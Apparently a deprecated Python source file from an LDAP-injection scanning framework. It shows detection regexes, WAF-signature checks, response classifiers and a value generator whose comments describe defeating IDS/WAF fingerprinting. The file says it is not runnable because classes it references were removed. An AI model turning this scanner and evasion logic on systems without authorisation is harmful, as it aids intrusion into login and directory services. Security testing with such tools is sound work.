#!/usr/bin/env python3
"""
Agent389.py -- DEPRECATED MONOLITH (pre-v16)
================================================
This file is being decomposed into core/ (see Agent389_IMPLEMENTATION_FINAL.md
and the "decompose the monolith" migration tracked in this project's
conversation history). It is kept for reference only and is NOT the agent's
entry point -- use `python3 main.py --target <url>` or the installed
`agent389` console script instead; both run core/agent.py's
Agent389Orchestrator (Stages 1-7), which this file predates.

Classes already confirmed superseded by tested core/ equivalents have been
removed from this file (each removal left a one-line pointer to where its
replacement now lives). What remains below is: (a) module-level constants/
regexes some core/ modules do not yet duplicate, and (b) classes not yet
triaged or ported -- see the migration status table in this project's
conversation history for the full EXISTS / SUPERSEDED / NOT-YET-PORTED
classification of everything that was in this file.

Original v15.0 banner (kept for provenance, no longer accurate -- this file
is not the "autonomous adaptive engine" anymore; core/agent.py is):
    AGENT389 V15.0 -- AUTONOMOUS ADAPTIVE ENGINE
    ENTERPRISE-GRADE DETECTION ENGINE -- ANY-ONE-METHOD ARCHITECTURE
    !! Authorised security testing only !!
"""

from __future__ import annotations

# Deprecation guard, placed immediately after the one statement Python
# requires to precede it (the future-import above) and before anything else
# in this file executes. This file is reference-only now: several classes
# below were removed as superseded (see the module docstring) and some of
# what remains references them (e.g. AdaptiveBudgetManager's class body
# reads BudgetMode at class-definition time), so simply importing or running
# the rest of this module top-to-bottom can raise a NameError. Checking here
# -- before any class body below gets a chance to execute -- guarantees a
# direct run always prints this message instead of that NameError.
if __name__ == "__main__":
    import sys as _sys
    print(
        "Agent389.py is deprecated and no longer independently runnable --\n"
        "its orchestrator and config classes have been migrated to core/,\n"
        "and some classes still in this file now reference them.\n"
        "Run:  python3 main.py --target <url>\n"
        "  or: agent389 --target <url>   (after `pip install -e .`)",
        file=_sys.stderr,
    )
    _sys.exit(1)

# ═══════════════════════════════════════════════════════════════════════════════
# §1  STDLIB IMPORTS
# ═══════════════════════════════════════════════════════════════════════════════
import argparse
import hashlib
import ipaddress
import json
import math
import os
import random
import re
import socket
import statistics
import string
import struct
import sys
import threading
import time
import traceback
import uuid
import warnings
import ssl as _ssl
import struct as _struct
import copy
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
from typing import (
    Any, Dict, List, Optional, Set, Tuple, Union
)
from urllib.parse import (
    parse_qs, quote, urljoin, urlparse, urlunparse, urlencode
)

# ── Third-party (graceful degradation) ──────────────────────────────────────
try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    import urllib3
    urllib3.disable_warnings()
    _REQUESTS_OK = True
except ImportError:
    print("[FATAL] 'requests' library required: pip install requests")
    sys.exit(1)

try:
    from bs4 import BeautifulSoup
    _BS4_OK = True
except ImportError:
    _BS4_OK = False

try:
    import dnslib
    import dnslib.server
    _DNSLIB_OK = True
except ImportError:
    _DNSLIB_OK = False

warnings.filterwarnings("ignore")


# ═══════════════════════════════════════════════════════════════════════════════
# §2  VERSION & METADATA
# ═══════════════════════════════════════════════════════════════════════════════

VERSION    = "15.0"
BUILD_DATE = "2026-05"
TOOL_NAME  = "Agent389"

BANNER = r"""
   _____                         __ ________    ______  ________ 
  /  _  \    ____   ____   _____/  |\_____  \  /  __  \/   __   \
 /  /_\  \  / ___\_/ __ \ /    \   __\_(__  <  >      <\____    /
/    |    \/ /_/  >  ___/|   |  \  | /       \/   --   \  /    / 
\____|__  /\___  / \___  >___|  /__|/______  /\______  / /____/  
        \//_____/      \/     \/           \/        \/          

    [ Tactical LDAP Injection Framework | Agent: 389 ]
     [ Architect: Abinav3ac | project-hellhound-org ]
"""

# ═══════════════════════════════════════════════════════════════════════════════
# §3  CONSOLE LAYER
# ═══════════════════════════════════════════════════════════════════════════════

_VERBOSE: bool = False
_QUIET:   bool = False
_lock     = threading.Lock()

# ─────────────────────────────────────────────────────────────────────────────
# ANSI COLORS
# ─────────────────────────────────────────────────────────────────────────────
class C:
    RESET = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    RED = "\033[31m"; GREEN = "\033[32m"; YELLOW = "\033[33m"
    BLUE = "\033[34m"; MAGENTA = "\033[35m"; CYAN = "\033[36m"; WHITE = "\033[37m"
    BRED = "\033[91m"; BGREEN = "\033[92m"; BYELLOW = "\033[93m"
    BBLUE = "\033[94m"; BMAGENTA = "\033[95m"; BCYAN = "\033[96m"; BWHITE = "\033[97m"

def color(text, *styles):
    return "".join(styles) + str(text) + C.RESET

def label(tag, text, tc=C.BBLUE):
    return f"{color('[',C.DIM)}{color(tag,tc,C.BOLD)}{color(']',C.DIM)} {text}"

def ok(t):       tprint(label("+",        t, C.BGREEN))
def warn(t):     tprint(label("!",        t, C.BYELLOW))
def err(t):      tprint(label("-",        t, C.BRED))
def info(t):     tprint(label("*",        t, C.BCYAN))
def success(t):  tprint(label("+",        t, C.BGREEN))
def found(t):    tprint(label("FOUND",    t, C.BCYAN))
def js_ep(t):    tprint(label("JS",       t, C.BMAGENTA))
def phase_print(t): tprint(label("PHASE",    t, C.BMAGENTA))

def tprint(*a, **kw):
    with _lock:
        print(*a, **kw)

def vprint(msg):
    if _VERBOSE:
        tprint(f"  {color('[v]', C.DIM)} {color(msg, C.DIM)}")

def vdim(msg):
    if _VERBOSE:
        tprint(color(f"    ↳ {msg}", C.DIM))

def section(title):
    bar = color("─" * 72, C.DIM + C.CYAN)
    tprint(f"\n{bar}")
    tprint(f"  {color('  ' + title + '  ', C.BOLD + C.BCYAN)}")
    tprint(f"{bar}")

def progress(cur, tot, w=28):
    pct = cur / tot if tot else 0
    filled = int(pct * w)
    b = color("█" * filled, C.BCYAN) + color("░" * (w - filled), C.DIM)
    return f"[{b}] {color(f'{int(pct*100):3d}%', C.BWHITE)} {color(f'{cur}/{tot}', C.DIM)}"

# ─── Enterprise Phase Banner ─────────────────────────────────────────────────
_PHASE_COLORS = {
    0: C.BBLUE,    # Pre-flight
    1: C.BCYAN,    # Intelligence
    2: C.BMAGENTA, # Discovery
    3: C.BYELLOW,  # Risk Analysis
    4: C.BRED,     # Injection
    5: C.BGREEN,   # Results
}
_PHASE_ICONS = {0:"⚙", 1:"🔍", 2:"🕸", 3:"⚠", 4:"💉", 5:"📊"}

def phase_header(number: int, name: str) -> None:
    """Enterprise-grade bordered phase banner with color and icon."""
    W = 78
    col = _PHASE_COLORS.get(number, C.BCYAN)
    icon = _PHASE_ICONS.get(number, "▶")
    inner = f"  {icon}  PHASE {number} — {name.upper()}  {icon}  "
    pad = max(0, W - 2 - len(inner))
    lp = pad // 2
    rp = pad - lp
    tprint(f"\n{col}╔{'═'*(W-2)}╗{C.RESET}")
    tprint(f"{col}║{' '*lp}{C.BOLD}{inner}{C.RESET}{col}{' '*rp}║{C.RESET}")
    tprint(f"{col}╚{'═'*(W-2)}╝{C.RESET}")

def phase_summary_box(title: str, rows: list, col: str = C.CYAN, width: int = 70) -> None:
    """Renders a labeled bordered box with key:value rows."""
    tprint(f"\n{col}┌{'─'*(width-2)}┐{C.RESET}")
    tprint(f"{col}│{C.RESET} {C.BOLD}{title.center(width-4)}{C.RESET} {col}│{C.RESET}")
    tprint(f"{col}├{'─'*(width-2)}┤{C.RESET}")
    for k, v in rows:
        line = f" {str(k).ljust(28)} │ {str(v)}"
        # strip ansi for length calc
        raw_line = re.sub(r'\x1b\[[0-9;]*m', '', line)
        pad = max(0, width - 3 - len(raw_line))
        tprint(f"{col}│{C.RESET}{line}{' '*pad} {col}│{C.RESET}")
    tprint(f"{col}└{'─'*(width-2)}┘{C.RESET}")

# Additional LDAP-specific markers (compatible with existing code)
def probe(msg: str)   -> None: 
    if _VERBOSE: tprint(label("PROBE", msg, "\x1b[35m"), file=sys.stderr)
def finding(msg: str) -> None: tprint(label("⚑ FOUND", msg, C.BRED))
def verbose(msg: str) -> None: 
    if _VERBOSE: tprint(label("VERBOSE", msg, C.DIM), file=sys.stderr)
def phase(msg: str)   -> None: tprint(label("PHASE", msg, C.BMAGENTA))
def detect_msg(m: str)-> None:
    if _VERBOSE: tprint(label("DETECT", m, C.BMAGENTA), file=sys.stderr)
def budget_msg(m: str)-> None:
    if _VERBOSE: tprint(label("BUDGET", m, C.BYELLOW), file=sys.stderr)
def bind_msg(m: str)  -> None:
    if _VERBOSE: tprint(label("BIND", m, C.BCYAN), file=sys.stderr)
def verify_msg_h(m: str)-> None: tprint(label("VERIFY", m, C.BYELLOW))

# ─────────────────────────────────────────────────────────────────────────────
# PARAMETER RISK SCORER — V7: LDAP-specific only (SQLi/cmdi keywords removed)
# ─────────────────────────────────────────────────────────────────────────────
_HIGH_RISK_RE = re.compile(
    r"user|uid|login|account|principal|sAMAccountName|"
    r"search|query|filter|ldap|dn|cn|ou|dc|"
    r"directory|member|group|role|credential",
    re.I
)
_MED_RISK_RE = re.compile(
    r"name|email|mail|id|value|text|data|param|"
    r"username|password|pass|pwd|token|session",
    re.I
)

def risk_score(name: str) -> int:
    if _HIGH_RISK_RE.search(name): return 2
    if _MED_RISK_RE.search(name):  return 1
    return 0

def prioritize_endpoints(eps: List[Endpoint]) -> List[Endpoint]:
    """Sort endpoints by risk score for UI presentation."""
    def score_ep(e: Endpoint) -> float:
        s = 0.0
        for p in e.params:
            rs = risk_score(p)
            if rs == 2: s += 10.0
            if rs == 1: s += 2.0
        if e.is_auth_ep: s += 5.0
        if e.method == "POST": s += 3.0
        return s
    return sorted(eps, key=score_ep, reverse=True)



def print_finding_card(f: "HandoffFinding", idx: int = 0) -> None:
    """CMDinj-style per-finding inline card — mirrors print_report() findings block."""
    sev_map = {
        "CRITICAL": C.BRED,
        "HIGH":     C.BYELLOW,
        "MEDIUM":   C.BCYAN,
        "LOW":      C.DIM,
    }
    sev_col = sev_map.get(f.severity, C.BCYAN)

    inj_label = f.payload_technique
    if f.verification_grade == "CONFIRMED":
        inj_label += " [CONFIRMED]"
    elif f.verification_grade == "PROBABLE":
        inj_label += " [PROBABLE]"
    if getattr(f, "oob_triggered", False):
        inj_label += " [OOB]"

    # Risk label from severity
    risk_label = color(f.severity, sev_col, C.BOLD)

    num = color(f"#{idx}", C.BRED, C.BOLD) if idx else ""
    tprint(f"\n  {num}  {color(f.http_method, C.BYELLOW)}  {color(f.endpoint_url, C.BWHITE)}")
    tprint(f"  {color('  param    :', C.DIM)} {color(f.parameter_name, sev_col, C.BOLD)}  {risk_label}")
    tprint(f"  {color('  technique:', C.DIM)} {color(inj_label, C.BMAGENTA)}")
    tprint(f"  {color('  grade    :', C.DIM)} {color(f.verification_grade, C.BCYAN)}")
    conf = getattr(f, 'reproduction_confidence', 0)
    tprint(f"  {color('  confidence:', C.DIM)} {color(str(conf) + '%', C.BGREEN if conf >= 70 else C.BYELLOW)}")

    raw_pl  = f.payload_raw
    tprint(f"  {color('  payload  :', C.DIM)} {color(raw_pl[:120], C.BRED)}")

    # [V15 E9] Show detection method and confidence prominently
    impact = getattr(f, 'impact_scenario', '') or f.exploiter_context.get('impact', {}).get('scenario', '')
    if impact and "Detection method:" in impact:
        tprint(f"  {color('  method   :', C.DIM)} {color(impact[:120], C.BGREEN)}")
    elif impact:
        tprint(f"  {color('  impact   :', C.DIM)} {color(impact[:110], C.BYELLOW)}")

    curl = f.curl_poc[:140]
    tprint(f"  {color('  curl     :', C.DIM)} {color(curl, C.BYELLOW)}")

    if f.auth_state == "auth":
        tprint(f"  {color('  auth     :', C.DIM)} {color('Authenticated session', C.BCYAN)}")


# [removed 42 lines -- class StatusBoard superseded by core/agent.py + core/__main__.py console summary]



# ═══════════════════════════════════════════════════════════════════════════════
# §4  REGEX ARSENAL — Detection patterns only
# ═══════════════════════════════════════════════════════════════════════════════

# Primary LDAP error pattern — HIGH confidence (framework-specific, not generic)
LDAP_ERRORS_RE = re.compile(
    r"InvalidSearchFilterException|LDAPException|javax\.naming|"
    r"NamingException|com\.sun\.jndi|"
    r"PartialResultException|DirectoryException|"
    r"LdapReferralException|SchemaViolationException|"
    r"AttributeInUseException|NoSuchAttributeException|"
    r"InvalidAttributeIdentifierException|"
    r"LdapErr\s*,\s*DSID-[0-9A-F]+|DSID-[0-9A-F]{8}|"
    r"0000208D|00000525|80090308|8007052E|80070005|"
    r"ldap_bind|ldap_search|ldap_connect|ldap_read|ldap3\.|"
    r"python-ldap|ldapjs\.|ldaps?://[a-z0-9._-]+|"
    r"System\.DirectoryServices|DirectoryServicesCOMException|"
    r"Active\s+Directory.*error|net\.ldap|spring.?security.?ldap|"
    r"org\.springframework\.ldap|com\.unboundid\.ldap",
    re.I,
)

# LOW confidence LDAP error indicators — used for supplemental scoring only
LDAP_ERRORS_LOW_RE = re.compile(
    r"invalid\s+filter|filter\s+syntax|"
    r"bad\s+search\s+filter|bad\s+assertion|"
    r"sizelimit\s+exceeded|timelimit\s+exceeded|"
    r"unwilling\s+to\s+perform|no\s+such\s+object|"
    r"no\s+such\s+attribute|constraint\s+violation|"
    r"error\s+code\s*[=:]\s*(?:32|33|34|48|49|50|51|52|53|54|64|65|66|67|68|69|70|71|80)\b|"
    r"(?:result|error|ldap)\s*(?:code)?\s*[=:]\s*"
    r"(?:49|32|33|34|48|50|51|52|53|54|64|65|66|67|68|69|70|71|80)\b",
    re.I,
)

# Auth success indicators — HIGH confidence (explicit keywords)
AUTH_SUCCESS_HIGH_RE = re.compile(
    r"\b(logout|sign.out|authenticated|dashboard|admin.panel|control.panel|"
    r"authorized|session.active|access\s+granted|valid\s+(?:user|login|credentials?)|"
    r"user.menu|user.avatar|logout.btn|sign.out.link|account.menu|profile|"
    r"flag\{|HTB\{|ROOT\{)\b",
    re.I,
)

# Auth success indicators — LOW confidence (generic words)
AUTH_SUCCESS_LOW_RE = re.compile(
    r"\b(my.account|login\s+success|"
    r"you\s+are\s+(?:logged|connected|authenticated)\b|"
    r"vous\s+[êe]tes\s+connect|bienvenue|connexion\s+r.ussie|"
    r"bienvenido|acceso\s+concedido|willkommen|erfolgreich\s+angemeldet|"
    r"bem.vindo|acesso\s+permitido)\b",
    re.I,
)

# Auth failure indicators — multilingual
AUTH_FAIL_RE = re.compile(
    r"invalid[\s_]+credentials?|authentication[\s_]+fail|"
    r"login[\s_]+fail|incorrect[\s_]+password|bad[\s_]+credentials?|"
    r"access[\s_]+denied|unauthori[sz]ed|"
    r"mauvais[\s_]+(?:login|mot\s+de\s+passe|identifiant)|"
    r"identifiant[\s_]+invalide|connexion[\s_]+(?:échouée|refusée)|"
    r"mot[\s_]+de[\s_]+passe[\s_]+incorrect|"
    r"falsches[\s_]+passwort|benutzername[\s_]+falsch|"
    r"anmeldung[\s_]+fehlgeschlagen|"
    r"contraseña[\s_]+incorrecta|usuario[\s_]+no[\s_]+válido|"
    r"credenziali[\s_]+errate|senha[\s_]+incorreta|"
    r"wrong[\s_]+(?:password|username|credentials?)|"
    r"(?:user|account)[\s_]+not[\s_]+found|login[\s_]+incorrect",
    re.I,
)

# Lockout indicators — prevents false signals during verification
_LOCKOUT_RE = re.compile(
    r"account\s+locked|too\s+many\s+attempts|locked\s+out|"
    r"temporary\s+block|retry\s+later|suspicious\s+activity|"
    r"blocked\s+due\s+to\s+security",
    re.I,
)

# HTML class-based auth failure (language-agnostic)
AUTH_FAIL_HTML_RE = re.compile(
    r'class=["\'][^"\']*(?:error|alert[\s_-]*danger|login[\s_-]*error|'
    r'auth[\s_-]*error|invalid[\s_-]*credential|form[\s_-]*error|'
    r'message[\s_-]*error|alert[\s_-]*red|flash[\s_-]*error)[^"\']*["\']|'
    r'id=["\'][^"\']*(?:error[\s_-]*message|login[\s_-]*error|'
    r'auth[\s_-]*fail|invalid[\s_-]*msg)[^"\']*["\']',
    re.I,
)

# LDAP filter reflection in response (v3.0 expanded)
LDAP_FILTER_REFLECT_RE = re.compile(
    r"\(&\s*\([a-zA-Z]+=|\(objectClass=\w+\)|\(\|\s*\(uid=|"
    r"\(\|\s*\(cn=|filter\s+(?:used|applied|executed)\s*[:\-]?\s*[\(\[]|"
    r"Bad\s+filter\s*:\s*[\(\[]|filter\s+error.*[\(\[]|"
    r"^\s*\(&|^\s*\(\||"
    r"(?:search|query)\s+filter\s*[=:]\s*[\(\[]",
    re.I | re.M,
)

# Protected path patterns (for redirect detection)
PROTECTED_PATH_RE = re.compile(
    r"/(dashboard|admin|panel|portal|home|account|profile|"
    r"management|settings|overview|control|users|directory|protected)",
    re.I,
)

# Dynamic token pattern (for normalized hashing)
DYNAMIC_TOKEN_RE = re.compile(
    r"(?:csrf|nonce|token|_token|requestId|viewstate|__viewstate|"
    r"authenticity_token|_csrf)\s*[:=]\s*[\"']?[a-zA-Z0-9+/=_\-]{8,}[\"']?|"
    r"\b\d{10,13}\b|"
    r"[0-9a-f]{8}-(?:[0-9a-f]{4}-){3}[0-9a-f]{12}|"
    r'"_csrf"\s*:\s*"[a-zA-Z0-9\-_]{10,}"',
    re.I,
)

# Static file extensions (skip in crawler)
STATIC_EXT_RE = re.compile(
    r'\.(js|css|png|jpg|jpeg|gif|svg|ico|woff|woff2|ttf|'
    r'map|pdf|zip|gz|mp4|mp3|avi|mov)$',
    re.I,
)

# Auth endpoint path patterns
AUTH_EP_RE = re.compile(
    r"/login|/signin|/auth|/sso|/bind|/token|/session|/oidc|/saml|/cas",
    re.I,
)

# LDAP metacharacter set
LDAP_METACHAR_SET = ["*", "(", ")", "|", "&", "\\", "\x00", "%00"]

# JS endpoint extraction patterns
JS_FETCH_RE    = re.compile(
    r"""(?:fetch|axios\.(?:get|post|put|delete|patch))\s*"""
    r"""\(\s*[`'"](\/[^`'"?#\s]{1,200})[`'"]""",
    re.I,
)
JS_API_PATH_RE = re.compile(
    r"""[`'"](\/api\/[v\d]*\/?[a-zA-Z0-9_\-\/]{1,100})[`'"]"""
)

# WAF signature patterns
WAF_SIGS: List[Tuple[str, re.Pattern]] = [
    ("Cloudflare",  re.compile(r"cloudflare|cf-ray",                   re.I)),
    ("Akamai",      re.compile(r"akamai|reference\s+#\d",              re.I)),
    ("Imperva",     re.compile(r"incapsula|imperva",                   re.I)),
    ("ModSecurity", re.compile(r"mod_security|modsecurity",            re.I)),
    ("AWS_WAF",     re.compile(r"aws-waf",                             re.I)),
    ("F5_BIGIP",    re.compile(r"bigip|tmui",                          re.I)),
    ("Generic",     re.compile(r"blocked.*request|security.?error|"
                               r"attack\s+detected",                   re.I)),
]


# ═══════════════════════════════════════════════════════════════════════════════
# §5  ENUMERATIONS
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 6 lines -- class Severity superseded by core/models.py]


# [removed 5 lines -- class VerificationGrade superseded by core/models.py]


# ─────────────────────────────────────────────────────────────────────────────
# [E1/E9] ANY-ONE-METHOD — confidence constants and detection method typing
# ANY single method succeeding = VULNERABLE. No requirement for all 3 to pass.
# ─────────────────────────────────────────────────────────────────────────────
# [removed 8 lines -- class DetectionMethodUsed superseded by core/models.py (detection_methods: List[str])]

# Method → confidence mapping (ANY-ONE principle)
METHOD_CONFIDENCE: Dict[str, int] = {
    "error-based":        95,
    "class-transition":   90,
    "filter-reflection":  85,
    "blind-boolean":      80,
    "multi-signal":       95,
    "timing-based":       60,
    "unknown":            50,
}

def method_from_signals(signals: List["DetectionSignal"]) -> str:
    """[E9] Derive detection method label from fired signal list."""
    if not signals:
        return "unknown"
    detectors = {s.detector for s in signals}
    if len(detectors) >= 2:
        return "multi-signal"
    d = next(iter(detectors))
    if d == "LDAPError":
        return "error-based"
    if d == "ClassTransition":
        return "class-transition"
    if d == "FilterReflection":
        return "filter-reflection"
    if d == "TimingOracle":
        return "timing-based"
    if d in ("BooleanDiff", "StructuralDiff", "BehavioralAnomaly"):
        return "blind-boolean"
    return "unknown"


# [removed 6 lines -- class ResponseClass superseded by core/detection_pipeline.py classify_response_class()]


def classify_response(resp: requests.Response, baseline: Baseline) -> str:
    """Wave 3: Categorize response with redirect history awareness (§7.1)."""
    if resp is None: return ResponseClass.STATIC.value
    
    # 1. Direct Redirects
    if resp.status_code in (301, 302, 303, 307, 308):
        return ResponseClass.REDIRECT.value
        
    # 2. History-based Redirects (Chains)
    if resp.history:
        for r in resp.history:
            if r.status_code in (301, 302, 303, 307, 308):
                # If we landed on a dashboard after a redirect, it's a success-redirect
                if PROTECTED_PATH_RE.search(urlparse(resp.url).path):
                    return ResponseClass.REDIRECT.value
                
    # 3. LDAP Errors
    body = resp.text or ""
    if LDAP_ERRORS_RE.search(body):
        return ResponseClass.ERROR.value
        
    # 4. Auth State (multilingual)
    if AUTH_SUCCESS_HIGH_RE.search(body):
        return ResponseClass.AUTH_SUCCESS.value
    if AUTH_FAIL_RE.search(body) or AUTH_FAIL_HTML_RE.search(body):
        return ResponseClass.AUTH_FAIL.value
    
    if AUTH_SUCCESS_LOW_RE.search(body):
        return ResponseClass.AUTH_SUCCESS.value

    return ResponseClass.STATIC.value


# [removed 8 lines -- class VolatilityClass superseded by core/models.py]


class AuthState(Enum):
    UNAUTH = "unauth"
    AUTH   = "auth"
    BOTH   = "both"


# [removed 7 lines -- class LDAPServerType superseded by core/models.py]


@dataclass
class ServerTypeProfile:
    """Wave 3: Weighted evidence profile for server type determination (§3.4)."""
    scores: Dict[str, int] = field(default_factory=lambda: {
        "ad": 0, "openldap": 0, "389ds": 0, "novell": 0, "oracle": 0
    })
    
    def add(self, server: str, weight: int):
        if server in self.scores:
            self.scores[server] += weight
            
    def best(self) -> str:
        top = max(self.scores, key=self.scores.get)
        return top if self.scores[top] > 0 else "generic"


# [removed 8 lines -- class BudgetMode superseded by core/models.py]


# [removed 8 lines -- class PayloadTier superseded by core/models.py]


# ═══════════════════════════════════════════════════════════════════════════════
# §6  CORE DATA MODELS
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 113 lines -- class ScanConfig superseded by core/models.py]


# [removed 29 lines -- class Endpoint superseded by core/models.py]


# [removed 86 lines -- class Baseline superseded by core/models.py]


# [removed 11 lines -- class Payload superseded by core/models.py]


@dataclass
class DetectionSignal:
    """
    A single fired detection signal from one detector.
    Aggregated across all detectors to produce finding score.
    """
    detector:  str
    score:     float
    indicator: str
    evidence:  str  = ""


# [removed 15 lines -- class RawLDAPFinding superseded by core/models.py]


# [removed 8 lines -- class InconclusiveFinding superseded by core/models.py]


# [removed 80 lines -- class HandoffFinding superseded by core/models.py]


# [removed 75 lines -- class ScanHandoff superseded by core/models.py]


# ═══════════════════════════════════════════════════════════════════════════════
# §7  HELPER UTILITIES
# ═══════════════════════════════════════════════════════════════════════════════

def _body_hash(text: str) -> str:
    """Raw MD5 hash of response body."""
    return hashlib.md5(
        text.encode("utf-8", errors="replace")
    ).hexdigest()


def _norm_body_hash(text: str) -> str:
    """
    Normalized hash — strips dynamic tokens, collapses whitespace.
    Used for replay consistency checks.
    """
    normalized = DYNAMIC_TOKEN_RE.sub("__DYN__", text)
    normalized = re.sub(r'\d+', '__NUM__', normalized)
    normalized = re.sub(r'\s+', ' ', normalized).strip()
    return hashlib.md5(
        normalized.encode("utf-8", errors="replace")
    ).hexdigest()


def _tokenize_4gram(text: str) -> Set[str]:
    """4-gram shingle set for Jaccard similarity."""
    cleaned = re.sub(
        r"\s+", " ",
        DYNAMIC_TOKEN_RE.sub("__D__", text)
    ).strip().lower()[:4000]
    if len(cleaned) <= 4:
        return set(cleaned)
    return {cleaned[i:i + 4] for i in range(len(cleaned) - 3)}


def normalize_json_response(text: str) -> str:
    """
    ENHANCEMENT #8: Normalize JSON responses to prevent false positives from trivial dynamic values.
    - Sorts JSON keys for consistent ordering
    - Replaces numeric IDs with __ID__
    - Strips CSRF/nonce fields
    - Removes timestamps and UUIDs
    """
    try:
        data = json.loads(text)
        
        def normalize_value(v):
            if isinstance(v, dict):
                # Strip CSRF/nonce/token fields
                filtered = {k: normalize_value(v) for k, v in v.items()
                           if not re.search(r"csrf|nonce|token|_token", k, re.I)}
                # Sort keys for consistency
                return json.dumps(filtered, sort_keys=True, separators=(',', ':'))
            elif isinstance(v, list):
                return json.dumps([normalize_value(item) for item in v], separators=(',', ':'))
            elif isinstance(v, str):
                # Replace UUIDs and timestamps
                v = re.sub(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}', '__UUID__', v, flags=re.I)
                v = re.sub(r'\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}', '__TS__', v)
                # Replace numeric IDs
                v = re.sub(r'\b\d{5,}\b', '__ID__', v)
                return v
            elif isinstance(v, (int, float)):
                # Replace all numeric values except small constants
                if abs(v) > 1000:
                    return '__NUM__'
                return str(v)
            else:
                return str(v)
        
        normalized_data = normalize_value(data)
        return normalized_data if isinstance(normalized_data, str) else json.dumps(normalized_data, sort_keys=True)
    except (json.JSONDecodeError, ValueError, TypeError):
        # Not valid JSON - return as-is
        return text


def sim_delta(a: str, b: str) -> float:
    """
    Jaccard-based similarity delta.
    0.0 = identical, 1.0 = completely different.
    Applies dynamic token normalization before computing shingles.
    ENHANCEMENT #8: Now normalizes JSON responses for better comparison.
    """
    if not a and not b:
        return 0.0
    if not a or not b:
        return 1.0
    
    # ENHANCEMENT #8: Try JSON normalization if both look like JSON
    if a.strip().startswith('{') or a.strip().startswith('['):
        a = normalize_json_response(a)
    if b.strip().startswith('{') or b.strip().startswith('['):
        b = normalize_json_response(b)
    
    a_norm = re.sub(r'\d+', '__N__',
                    DYNAMIC_TOKEN_RE.sub("__D__", a))
    b_norm = re.sub(r'\d+', '__N__',
                    DYNAMIC_TOKEN_RE.sub("__D__", b))
    sa, sb = _tokenize_4gram(a_norm), _tokenize_4gram(b_norm)
    if not sa and not sb:
        return 0.0
    inter = len(sa & sb)
    union = len(sa | sb)
    return 1.0 - (inter / union) if union else 0.0


def classify_response_body(body: str, status: int, cookies: Set[str],
                           has_prior_baseline: bool = False,
                           baseline: Any = None,
                           headers: Optional[Dict[str, str]] = None) -> str:
    """
    Unified response classifier for both baseline and injection stages.
    Returns a ResponseClass value.
    Eliminates Score=1.0 root cause by ensuring identical matching logic.
    Detects WAF block pages/redirects and flags them as ERROR class.
    """
    # Check for WAF signatures in body
    for name, pat in WAF_SIGS:
        if pat.search(body):
            return ResponseClass.ERROR.value

    # Check for WAF in headers or Location header
    if headers:
        # Check Location header for WAF keywords if redirect
        loc = headers.get("Location", "")
        if status in (301, 302, 303, 307, 308) and loc:
            if any(k in loc.lower() for k in ("captcha", "challenge", "block", "waf", "cloudflare", "imperva", "akamai")):
                return ResponseClass.ERROR.value
        # Check all header names/values for WAF signatures
        for h_name, h_val in headers.items():
            h_name_l = h_name.lower()
            h_val_l = h_val.lower()
            if any(x in h_name_l or x in h_val_l for x in ("cf-ray", "cf-cache-status", "cloudflare", "incapsula", "imperva", "akamai", "mod_security", "modsecurity", "aws-waf", "aws-limiter")):
                return ResponseClass.ERROR.value

    if status in (301, 302, 303, 307, 308):
        return ResponseClass.REDIRECT.value

    if status in (500, 502, 503) or LDAP_ERRORS_RE.search(body):
        return ResponseClass.ERROR.value

    # Primary detection: Auth success
    is_success = bool(AUTH_SUCCESS_HIGH_RE.search(body) or AUTH_SUCCESS_LOW_RE.search(body))
    
    if is_success:
        if has_prior_baseline and baseline:
            # Injection mode: success only if NOT already in baseline
            bl_success = bool(AUTH_SUCCESS_HIGH_RE.search(baseline.body) or AUTH_SUCCESS_LOW_RE.search(baseline.body))
            if not bl_success:
                return ResponseClass.AUTH_SUCCESS.value
        else:
            # Baseline mode or no baseline
            return ResponseClass.AUTH_SUCCESS.value

    # Form vanished (auth bypass indicator) - only in injection mode
    if has_prior_baseline and baseline:
        baseline_had_real_form = 'action=' in baseline.body.lower() if baseline.has_form else False
        if (baseline.has_form and baseline_had_real_form
                and status == 200
                and not re.search(r"<form[\s>]", body, re.I)
                and not (AUTH_FAIL_RE.search(body)
                         or AUTH_FAIL_HTML_RE.search(body))):
            return ResponseClass.AUTH_SUCCESS.value

    # New session cookie issued - only in injection mode
    if has_prior_baseline and baseline:
        new_ck = cookies - baseline.cookies
        if any(re.search(r"session|auth|token|jwt|sid|access", c, re.I) for c in new_ck):
            return ResponseClass.AUTH_SUCCESS.value

    # Auth failure patterns
    if (AUTH_FAIL_RE.search(body)
            or AUTH_FAIL_HTML_RE.search(body)
            or status in (401, 403)):
        return ResponseClass.AUTH_FAIL.value

    return ResponseClass.STATIC.value


def classify_response(resp: "requests.Response",
                      baseline: Any) -> str:
    """Compatibility wrapper for DetectionPipeline."""
    return classify_response_body(
        body=resp.text or "",
        status=resp.status_code,
        cookies={c.name for c in resp.cookies},
        has_prior_baseline=True,
        baseline=baseline,
        headers=dict(resp.headers) if resp is not None else None
    )


def classify_baseline_response(resp: "requests.Response") -> str:
    """Compatibility wrapper for BaselineCollector."""
    return classify_response_body(
        body=resp.text or "",
        status=resp.status_code,
        cookies={c.name for c in resp.cookies},
        has_prior_baseline=False,
        headers=dict(resp.headers) if resp is not None else None
    )


def safe_val(param_name: str, suffix: str = "") -> str:
    """
    Generate a semantically appropriate safe value for a parameter.
    Used for baseline collection (with randomized suffix).
    ENHANCEMENT #5: Passwords now use truly random values to defeat IDS fingerprinting.
    """
    import secrets
    if not suffix:
        suffix = str(random.randint(1000, 9999))
    nl = param_name.lower()
    if any(k in nl for k in ("user", "uid", "login", "account", "principal")):
        return f"user{suffix}"
    if any(k in nl for k in ("email", "mail")):
        return f"user{suffix}@test.invalid"
    if any(k in nl for k in ("pass", "pwd", "cred", "secret", "pin")):
        # ENHANCEMENT #5: Random password per request instead of deterministic "S@fe8472!"
        # This defeats IDS/WAF signature matching on safe values
        return secrets.token_urlsafe(12)
    if any(k in nl for k in ("search", "query", "q", "find")):
        return f"query{suffix}"
    if any(k in nl for k in ("filter", "ldap")):
        return f"(cn=base{suffix})"
